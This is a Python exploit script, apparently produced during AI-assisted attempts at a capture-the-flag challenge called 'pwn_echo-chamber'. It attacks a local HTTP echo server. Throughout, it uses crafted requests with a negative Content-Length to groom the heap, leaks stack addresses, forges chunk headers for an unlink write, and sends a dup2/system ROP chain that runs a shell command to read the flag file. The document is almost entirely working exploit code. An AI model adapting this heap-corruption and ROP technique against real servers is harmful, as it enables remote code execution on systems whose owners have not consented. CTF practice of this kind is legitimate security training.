#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

SRC_MARK = b"S52SRC!!"
TRIG_MARK = b"S52TRIG"


def p64(x: int) -> bytes:
    return struct.pack("<Q", x & ((1 << 64) - 1))


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def load_segments(elf: Path) -> list[tuple[int, int, int, int, str]]:
    out = subprocess.check_output(["readelf", "-lW", str(elf)], text=True)
    segs = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 8 and parts[0] == "LOAD":
            off = int(parts[1], 16)
            vaddr = int(parts[2], 16)
            filesz = int(parts[4], 16)
            memsz = int(parts[5], 16)
            flags = " ".join(parts[6:-1])
            segs.append((off, vaddr, filesz, memsz, flags))
    return segs


def file_gadget_offset(elf: Path, needle: bytes) -> int:
    data = elf.read_bytes()
    segs = load_segments(elf)
    pos = data.find(needle)
    while pos >= 0:
        for off, vaddr, filesz, _memsz, flags in segs:
            if "E" in flags and off <= pos < off + filesz:
                return vaddr + (pos - off)
        pos = data.find(needle, pos + 1)
    raise RuntimeError(f"gadget {needle.hex()} not found in executable segment")


def shrink_old_victim_free(payload: bytes) -> bytes:
    """Make old victim cleanup free only a tiny prefix of the echo body.

    The gpt-09 payload normally forges the old victim body chunk as one huge
    heap chunk. When handle_connection later runs free(body), that releases the
    whole region that now contains live Worker/pthread helper allocations. For
    the socket-only composition we want the echo, but not the destructive full
    free. Corrupt the old body chunk header to a small valid chunk and install a
    plausible next-chunk header inside the already-read prefix.
    """
    if os.environ.get("SHRINK_OLD_FREE", "1") == "0":
        return payload
    buf = bytearray(payload)
    p = p9.SOURCE_TO_VICTIM
    body_hdr = p - 0x10
    small = int(os.environ.get("OLD_FREE_SIZE", "0x31"), 0)
    next_off = body_hdr + (small & ~0xF)
    # The old victim Content-Length Header was already parsed before this
    # overflow. Shrink its chunk too so free(header) sees the body header at the
    # correct next-chunk boundary instead of overlapping it.
    buf[0x18:0x20] = p64(0x31)
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(small)
    if next_off + 0x50 <= len(buf):
        buf[next_off:next_off + 8] = p64(small & ~0xF)
        buf[next_off + 8:next_off + 16] = p64(0x41)
        buf[next_off + 0x40 + 8:next_off + 0x40 + 16] = p64(0x1)
    return bytes(buf)


def limited_blocked_post(path: str, body_len: int, initial: bytes = b"") -> socket.socket:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, int(os.environ.get("OLD_RCVBUF", "0x800"), 0))
    if hasattr(socket, "TCP_WINDOW_CLAMP"):
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, int(os.environ.get("OLD_WINDOW_CLAMP", "0x1000"), 0))
    s.settimeout(5)
    s.connect(("127.0.0.1", p9.PORT))
    s.sendall(f"POST {path} HTTP/1.1\r\nContent-Length: {body_len}\r\n\r\n".encode() + initial)
    return s


def new_source() -> socket.socket:
    s = p9.connect()
    s.sendall(b"POST /S52SRC HTTP/1.1\r\nContent-Length: -1\r\n\r\n" + SRC_MARK)
    return s


def new_filler(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"POST /S52F{i:02d} HTTP/1.1\r\nContent-Length: 1024\r\n\r\nZ".encode())
    return s


def new_trigger() -> socket.socket:
    s = p9.connect()
    # key_len=1, val_len=16 gives a 0x30 Header chunk. In this arena pattern,
    # its chunk header is S+0x20, immediately after the source body chunk.
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\nK: " + TRIG_MARK + b"V" * 9 + b"\r\n")
    return s


def new_pad() -> socket.socket:
    s = p9.connect()
    s.sendall(b"GET /S52PAD HTTP/1.1\r\nA: \r\n")
    return s


def recv_body_prefix(sock: socket.socket, want: int, timeout: float = 1.0) -> bytes:
    end = time.time() + timeout
    sock.settimeout(0.05)
    last = b""
    while time.time() < end:
        try:
            data = sock.recv(want + 0x400, socket.MSG_PEEK)
        except socket.timeout:
            continue
        if data:
            last = data
        if b"\r\n\r\n" in data and len(data.split(b"\r\n\r\n", 1)[1]) >= want:
            return data.split(b"\r\n\r\n", 1)[1]
    if b"\r\n\r\n" not in last:
        raise RuntimeError("old victim leak missing HTTP header")
    return last.split(b"\r\n\r\n", 1)[1]


def build_source_stage(data_slot: int) -> bytes:
    # Total nread must be 0x3f before the one-byte primer.  After unlink the
    # source data pointer becomes data_slot-0x18; primer makes nread=0x40, so
    # the next read lands at (rbp-0x38)+0x40 == saved RIP.
    buf = bytearray(b"C" * 0x3F)
    trigger_off = 0x30
    buf[0x00:0x08] = p64(0)
    buf[0x08:0x10] = p64(0x34)  # fake previous chunk, non-main arena
    buf[0x10:0x18] = p64(data_slot - 0x18)
    buf[0x18:0x20] = p64(data_slot - 0x10)
    # Keep len(buf)==0x3f, but zero all header bytes we touch. The last high
    # byte of the size qword at offset 0x3f is not sent and is already zero.
    buf[trigger_off:trigger_off + 8] = p64(0x30)
    buf[trigger_off + 8:trigger_off + 15] = p64(0x34)[:7]  # clear prev_inuse, keep non-main
    return bytes(buf)


def dup2_sweep_chain(libc_base: int, maps, proc_pid: int | None, cmd_addr: int) -> bytes:
    libc = ROOT / "handout" / "pwn_echo-chamber" / "libc.so.6"
    system_addr = libc_base + p5.symbol_offset(libc, "system", 0x51240)
    dup2_addr = libc_base + p5.symbol_offset(libc, "dup2", 0xFE600)
    if proc_pid is None:
        pop_rdi = libc_base + file_gadget_offset(libc, b"\x5f\xc3")
        pop_rsi = libc_base + file_gadget_offset(libc, b"\x5e\xc3")
        ret = libc_base + file_gadget_offset(libc, b"\xc3")
    else:
        pop_rdi = p5.find_gadget(proc_pid, maps, b"\x5f\xc3")
        pop_rsi = p5.find_gadget(proc_pid, maps, b"\x5e\xc3")
        ret = p5.find_gadget(proc_pid, maps, b"\xc3")
    words: list[int] = [ret]
    for fd in range(3, 80):
        words += [pop_rdi, fd, pop_rsi, 1, dup2_addr]
    words += [ret, pop_rdi, cmd_addr, system_addr]
    return b"".join(p64(x) for x in words)


def single_fd_chain(libc_base: int, maps, proc_pid: int | None, cmd_addr: int, fd: int) -> bytes:
    libc = ROOT / "handout" / "pwn_echo-chamber" / "libc.so.6"
    system_addr = libc_base + p5.symbol_offset(libc, "system", 0x51240)
    dup2_addr = libc_base + p5.symbol_offset(libc, "dup2", 0xFE600)
    if proc_pid is None:
        pop_rdi = libc_base + file_gadget_offset(libc, b"\x5f\xc3")
        pop_rsi = libc_base + file_gadget_offset(libc, b"\x5e\xc3")
        ret = libc_base + file_gadget_offset(libc, b"\xc3")
    else:
        pop_rdi = p5.find_gadget(proc_pid, maps, b"\x5f\xc3")
        pop_rsi = p5.find_gadget(proc_pid, maps, b"\x5e\xc3")
        ret = p5.find_gadget(proc_pid, maps, b"\xc3")
    words = [ret, pop_rdi, fd, pop_rsi, 1, dup2_addr, ret, pop_rdi, cmd_addr, system_addr]
    return b"".join(p64(x) for x in words)


def recv_some(sock: socket.socket, timeout: float = 6.0) -> bytes:
    out = bytearray()
    end = time.time() + timeout
    sock.settimeout(0.15)
    while time.time() < end:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            continue
        except OSError:
            break
        if not c:
            break
        out += c
        if b"SEKAI{" in out:
            end = min(end, time.time() + 0.5)
    return bytes(out)


def run_once(verbose: bool = False) -> bytes:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    hb = int(os.environ.get("ECHO_HEAP_BASE", "0x55555555a000"), 0)
    old_len = int(os.environ.get("OLD_VICTIM_LEN", "0x1f000"), 0)
    old_tail = int(os.environ.get("OLD_VICTIM_TAIL", "0x800"), 0)
    p9.VICTIM_LEN = old_len
    p9.VICTIM_PRIME = old_len - old_tail
    p9.P_TO_A_CHUNK = old_len
    p9.P_TO_B_CHUNK = old_len + 0x40

    with tempfile.TemporaryDirectory(prefix="echo-s52rop-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            p9.prespawn()
            old_source_body = hb + 0x2740
            old_victim_body = old_source_body + p9.SOURCE_TO_VICTIM

            old_source = p9.blocked_post("/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
            old_victim = limited_blocked_post("/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
            old_trigger = p9.two_header_trigger(); socks.append(old_trigger); time.sleep(0.05)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
            time.sleep(0.2)

            old_payload = shrink_old_victim_free(p9.build_payload(old_source_body, old_victim_body))
            old_source.sendall(old_payload[len(p9.SRC_MARKER):]); time.sleep(0.05)
            old_trigger.sendall(b"\r\n")
            p9.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
            if proc.poll() is not None:
                raise RuntimeError(proc.stderr.read().decode(errors="replace"))

            source = new_source(); socks.append(source); time.sleep(0.025)
            for i in range(7):
                socks.append(new_filler(i)); time.sleep(0.025)
            pad = new_pad(); socks.append(pad); time.sleep(0.025)
            for i in range(7, 14):
                socks.append(new_filler(i)); time.sleep(0.025)
            trigger = new_trigger(); socks.append(trigger); time.sleep(0.25)

            if os.environ.get("USE_PROC_STACK"):
                old_body = p9.read_mem(proc.pid, old_victim_body, min(p9.VICTIM_LEN, 0x1000))
            else:
                if os.environ.get("DEBUG_OLD"):
                    def oq(addr: int) -> tuple[int, int]:
                        b = p9.read_mem(proc.pid, addr, 0x10)
                        return u64(b[:8]), u64(b[8:16])
                    print(f"old victim P={old_victim_body:#x}")
                    for off in (-0x10, 0, 0x20, 0x30, 0x40, 0x70, 0x300, 0x380):
                        print(f"  P{off:+#x}: {oq(old_victim_body + off)}")
                old_victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
                old_body = recv_body_prefix(old_victim, int(os.environ.get("OLD_PREFIX_NEED", "0x3d0"), 0), timeout=1.0)
            hits = p9.scan_stack_ptrs(old_body)
            if not hits:
                raise RuntimeError("no source stack leak")
            data_slot = hits[0][1] - 0x28E0

            no_proc = os.environ.get("NO_PROC") == "1"
            maps = []
            frames = []
            chal_base = 0
            if "LIBC_BASE" in os.environ:
                libc_base = int(os.environ["LIBC_BASE"], 0)
            else:
                maps = p5.parse_maps(proc.pid)
                libc_base = p5.base_for(maps, "/libc.so.6")
                chal_base = p5.base_for(maps, "/chal")
                frames = p5.readn_frames(proc.pid, chal_base)
            if os.environ.get("STOP_AFTER_OLD"):
                print(f"after_old proc_poll={proc.poll()} stack_hits={len(hits)} frames={len(frames)}")
                try:
                    status = (Path(f"/proc/{proc.pid}/status").read_text())
                    for line in status.splitlines():
                        if line.startswith(("State:", "Threads:")):
                            print(line)
                except Exception as e:
                    print(f"status read failed: {e}")
                for label, needle in [("source", SRC_MARK), ("trigger", TRIG_MARK), ("oldsrc", p9.SRC_MARKER)]:
                    try:
                        hs = p5.find_bytes(proc.pid, needle)
                        print(f"{label}_hits={len(hs)} " + ", ".join(f"{h:#x}" for h in hs[:8]))
                    except Exception as e:
                        print(f"{label}_hits error {e}")
                for f in frames:
                    print(f"  fd={int(f['fd'])} len={int(f['length']):#x} nread={int(f['nread']):#x} data={int(f['data']):#x} slot={int(f['data_slot']):#x}")
                if proc.poll() is not None and proc.stderr:
                    print(proc.stderr.read().decode(errors="replace"))
                return b""
            src_frame = next((f for f in frames if int(f["length"]) == 0xFFFFFFFF and int(f["data_slot"]) == data_slot), None)
            if verbose:
                print(f"libc_base={libc_base:#x} source_data_slot={data_slot:#x}")
                if src_frame:
                    print(f"source frame data={int(src_frame['data']):#x} nread={int(src_frame['nread']):#x} fd={int(src_frame['fd'])}")
            stage = build_source_stage(data_slot)
            source.sendall(stage[len(SRC_MARK):])
            time.sleep(0.05)
            if os.environ.get("DEBUG_SOURCE") and not no_proc:
                maps2 = p5.parse_maps(proc.pid)
                frames2 = p5.readn_frames(proc.pid, chal_base)
                sf = next((f for f in frames2 if int(f["data_slot"]) == data_slot), None)
                if not sf:
                    print("debug frames after source stage:")
                    for f in frames2:
                        print(f"  fd={int(f['fd'])} len={int(f['length']):#x} nread={int(f['nread']):#x} data={int(f['data']):#x} slot={int(f['data_slot']):#x}")
                    raise RuntimeError("debug: source frame missing")
                saddr = int(sf["data"])
                taddr = saddr + 0x30
                def q(addr: int) -> tuple[int, int]:
                    b = p9.read_mem(proc.pid, addr, 0x10)
                    return u64(b[:8]), u64(b[8:16])
                print(f"debug S={saddr:#x} T={taddr:#x} data_slot={data_slot:#x} nread={int(sf['nread']):#x}")
                print(f"  fake={q(saddr)} links={q(saddr+0x10)}")
                print(f"  pad_or_mid={q(saddr+0x20)} T_hdr={q(taddr)} Tnext={q(taddr+0x30)}")
                print(f"  data_slot_q={u64(p9.read_mem(proc.pid, data_slot, 8)):#x}")
            trigger.sendall(b"\r\n")
            p9.recv_until(trigger, b"Try Harder.\n", limit=0x1000)
            time.sleep(0.1)
            if proc.poll() is not None:
                raise RuntimeError("died during source unlink: " + proc.stderr.read().decode(errors="replace"))
            if not no_proc:
                after = u64(p9.read_mem(proc.pid, data_slot, 8))
                expected = data_slot - 0x18
                if verbose:
                    print(f"data_slot after={after:#x} expected={expected:#x}")
                if after != expected:
                    raise RuntimeError(f"source unlink missed: {after:#x} != {expected:#x}")

            source.sendall(b"Z")
            time.sleep(0.05)
            rbp = data_slot + 0x20
            saved_rip = rbp + 8
            cmd = b"cat /app/flag.txt flag.txt 2>/dev/null\x00"
            use_sweep = os.environ.get("USE_SWEEP", "0") != "0"
            fd = int(src_frame["fd"]) if src_frame else int(os.environ.get("SOURCE_FD", "29"), 0)
            proc_for_chain = None if no_proc else proc.pid
            chain_builder = (lambda addr: dup2_sweep_chain(libc_base, maps, proc_for_chain, addr)) if use_sweep else (lambda addr: single_fd_chain(libc_base, maps, proc_for_chain, addr, fd))
            chain0 = chain_builder(saved_rip)
            cmd_addr = saved_rip + len(chain0)
            chain = chain_builder(cmd_addr)
            source.sendall(chain + cmd)
            try:
                source.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            return recv_some(source, timeout=6)
        finally:
            for s in socks:
                try: s.close()
                except OSError: pass
            if proc.poll() is None:
                try: os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError: pass
                try: proc.wait(timeout=1)
                except subprocess.TimeoutExpired: pass


def main() -> int:
    tries = int(os.environ.get("TRIES", "3"))
    verbose = bool(os.environ.get("VERBOSE"))
    for i in range(tries):
        try:
            if verbose:
                print(f"attempt {i+1}/{tries}")
            out = run_once(verbose=verbose)
            sys.stdout.buffer.write(out)
            sys.stdout.buffer.flush()
            if b"SEKAI{" in out:
                return 0
        except Exception as e:
            print(f"attempt {i+1} failed: {e}", file=sys.stderr)
            time.sleep(0.2)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
